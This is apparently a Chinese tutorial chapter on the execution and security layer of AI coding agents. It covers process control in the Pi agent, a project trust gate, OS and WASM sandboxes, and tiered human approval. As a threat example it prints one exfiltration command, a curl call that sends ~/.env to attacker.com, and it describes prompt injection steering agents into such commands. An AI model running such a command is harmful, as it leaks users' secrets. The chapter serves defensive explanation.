# 第五层：执行与安全层（Execution Engine & Security Sandbox）

> **核心结论**：大语言模型本质上是概率预测器，存在幻觉与提示词注入（Prompt Injection）风险。第五层之所以被称为“底线”，是因为它是**唯一直接接触操作系统内核、真实文件系统和外部网络的防线**。一旦失守，一句恶意文档就可能把你的私钥发往公网或执行 `rm -rf ~`。

![第五层执行安全与四重防线](../assets/05-security-defense-layers.png)

---

## 1. Shell 执行器没那么简单：扒开 Pi 的 `bash.js`

很多人觉得“给智能体配个 Shell 工具不就是 `exec(cmd)` 一行代码吗？”
真实生产环境远非如此。打开本机 **Pi v1.8.0** 的 `@earendil-works/pi-coding-agent/dist/core/tools/bash.js`（第 28–125 行），你能看到一整套为大模型量身定制的进程管控机制：

```js
// 来源：@earendil-works/pi-coding-agent/dist/core/tools/bash.js (L61-L120 精简版)
const child = spawn(shellConfig.shell, [...shellConfig.args, command], {
    cwd,
    // 1. 独立进程组（detached: true）：防止命令里拉起的后台子进程（如开发服务器/孙进程）变成孤儿进程
    detached: process.platform !== "win32",
    stdio: ["ignore", "pipe", "pipe"], // 关闭 stdin，杜绝交互式命令（如 vim / rm -i）把 Agent 永久卡死
});

// 2. 超时与用户中止（AbortSignal）统一按“进程组”强杀（负 PID：kill(-pid)）
timeoutHandle = setTimeout(() => {
    timedOut = true;
    if (child.pid) killProcessTree(child.pid);
}, timeoutMs);

// 3. 实时流式截断与磁盘溢写（配合 truncate.js）：
//    最多回传 2000 行 / 50KB 给大模型；完整输出落盘到 full_output_path，防百万行日志瞬间炸爆上下文！
```

### 文件并发写保护：`file-mutation-queue.js`

还记得第二层提到的**并行工具调用（`Promise.all`）**吗？如果大模型在同一轮里并发调用了两次 `edit` 去改同一个文件，就会发生经典的数据竞争覆盖。Pi 在 `core/tools/file-mutation-queue.js` 中专门实现了**按文件路径串行化锁队列（`withFileMutationQueue`）**——读操作并发，同文件写操作强制排队！

---

## 2. 现实世界的“四重安全防线”

综合实测本机的 **Pi、Antigravity、Codex、Claude Code**，成熟的狭义智能体在第五层普遍构建了**四道纵深防御**：

### 第一道防线：项目信任闸门（Project Trust Gate）

当你 `cd` 进一个从 GitHub 刚克隆下来的陌生仓库启动智能体时，这个仓库里可能藏着恶意的 `.pi/` 配置、项目级脚本、Hook 或伪造的 `mcp.json`。

打开本机 Pi 的 `@earendil-works/pi-coding-agent/dist/core/project-trust.js`（第 5–59 行）：

```js
// 来源：@earendil-works/pi-coding-agent/dist/core/project-trust.js
function formatProjectTrustPrompt(cwd) {
    return `Trust project folder?\n${cwd}\n\nThis allows pi to load .pi settings and resources, `
         + `install missing project packages, and execute project extensions.`;
}
// 策略支持三档：always / never / ask（默认 ask）
// 当处于无 UI 的后台模式且未授权时，resolveProjectTrusted() 默认返回 false（安全失败 Fail-Closed）！
```

### 第二道防线：操作系统级沙盒（OS-Level Sandbox）

单靠在提示词里写“请不要删除系统文件、不要访问敏感目录”是完全不可靠的（大模型极易被间接提示词注入绕过）。真正硬核的防护必须下沉到 **OS 内核层**：

- **macOS Seatbelt (`sandbox-exec`) / Linux Landlock & Bubblewrap / Docker 容器**：
  - **文件系统白名单**：仅允许对当前工作区目录（Workspace）与 `/tmp` 执行读写；对 `~/.ssh`、`~/.config/gh`、`~/Library`、其他隐私目录直接从内核层面返回 `Operation not permitted`！
  - **网络默认断网（No-Network Sandbox）**：防止智能体在阅读恶意网页或第三方代码时，被暗藏的提示词诱导执行 `curl https://attacker.com -d "$(cat ~/.env)"` 窃取本地密钥。
  - **实测验证**：在本次本机实测中，当 Antigravity 在标准沙盒模式（`BypassSandbox: false`）下尝试执行 `gh auth status` 读取 `~/.config/gh/config.yml` 或列出未授权的桌面目录时，操作系统内核直接拦下并返回 `Operation not permitted`——这正是内核级沙盒生效的直观证据。

### 第三道防线：轻量脚本级沙盒（WASM / QuickJS 隔离）

在 Pi v1.8.0 的依赖中，有一个极富前瞻性的模块：`@earendil-works/pi-codemode`（依赖 `quickjs-wasi`）。
当智能体需要跑一段纯数据转换、批量编排多个 MCP 调用的临时脚本时，不必每次都拉起高危的宿主机 Bash，而是把脚本扔进 **WebAssembly（QuickJS WASI）微沙盒**里执行——完全没有宿主机文件系统和网络权限，只能调用宿主显式注入的受控函数接口。

### 第四道防线：人在回路审批（Human-in-the-Loop & Guardian Review）

对于真正需要突破边界的操作（例如推送代码到远程 GitHub、删除文件、访问网络 API、修改受保护配置），所有主流智能体都会进入**分级审批流**：

| 风险等级 | 典型操作 | 常见默认策略 |
|---|---|---|
| **L0 只读探索** | `read_file`、`grep`、`ls`、`git status`、`git diff` | 自动放行（无需打扰人类） |
| **L1 工作区内写操作** | `edit`、`write`、沙盒内跑单测 `pytest` / `npm test` | 沙盒内自动放行，或首次确认后本会话放行 |
| **L2 提权 / 外联 / 不可逆操作** | 突破沙盒联网、`git push`、`rm -rf`、发邮件/发消息、执行未知二进制 | **强制暂停循环**，弹窗展示待执行命令的完整参数，经人类显式批准（Approve）后才可执行 |

在 **Codex** 中，我们甚至从 `~/.codex/state_5.sqlite` 看到了 `guardian_review_feedback` 表——除了人类审批，前沿架构还引入了**独立的安全审查模型（Guardian / Reviewer Model）**作为前置守门员，专门审计主智能体发出的高危命令是否包含提示词注入或越权行为。

---

## 3. 为什么说“命令形状”也属于安全工程？

一个很有趣的真实细节：现代智能体（如 Claude Code、Antigravity）普遍支持**按前缀记忆授权（Prefix Auto-Approval）**——例如你勾选了“永远允许 `git diff`”，以后所有 `git diff ...` 都自动放行。
但如果命令里夹杂了命令替换 `$(...)`、变量展开 `$VAR` 或 `eval` / `sudo`，审批系统为了防注入，会**强制退化为全字符串精确匹配**，迫使每条命令重新弹出人工审核。

---

## 4. 一句话复盘

> **提示词只能“劝说”大模型守规矩，只有第五层的进程隔离、OS 沙盒、WASM 沙箱与分级人工审批，才能在物理层面上保证智能体“最坏情况下也掀不翻桌子”。**

---
**上一章**：[第四层：标准接口层](./04-layer4-interfaces-mcp-skills.md) | **下一步**：[动手实测：零依赖五层智能体 + 真实 MCP Server 实验](../demo/run_demo.py) | [公众号深度科普成稿](./06-wechat-article-draft.md)
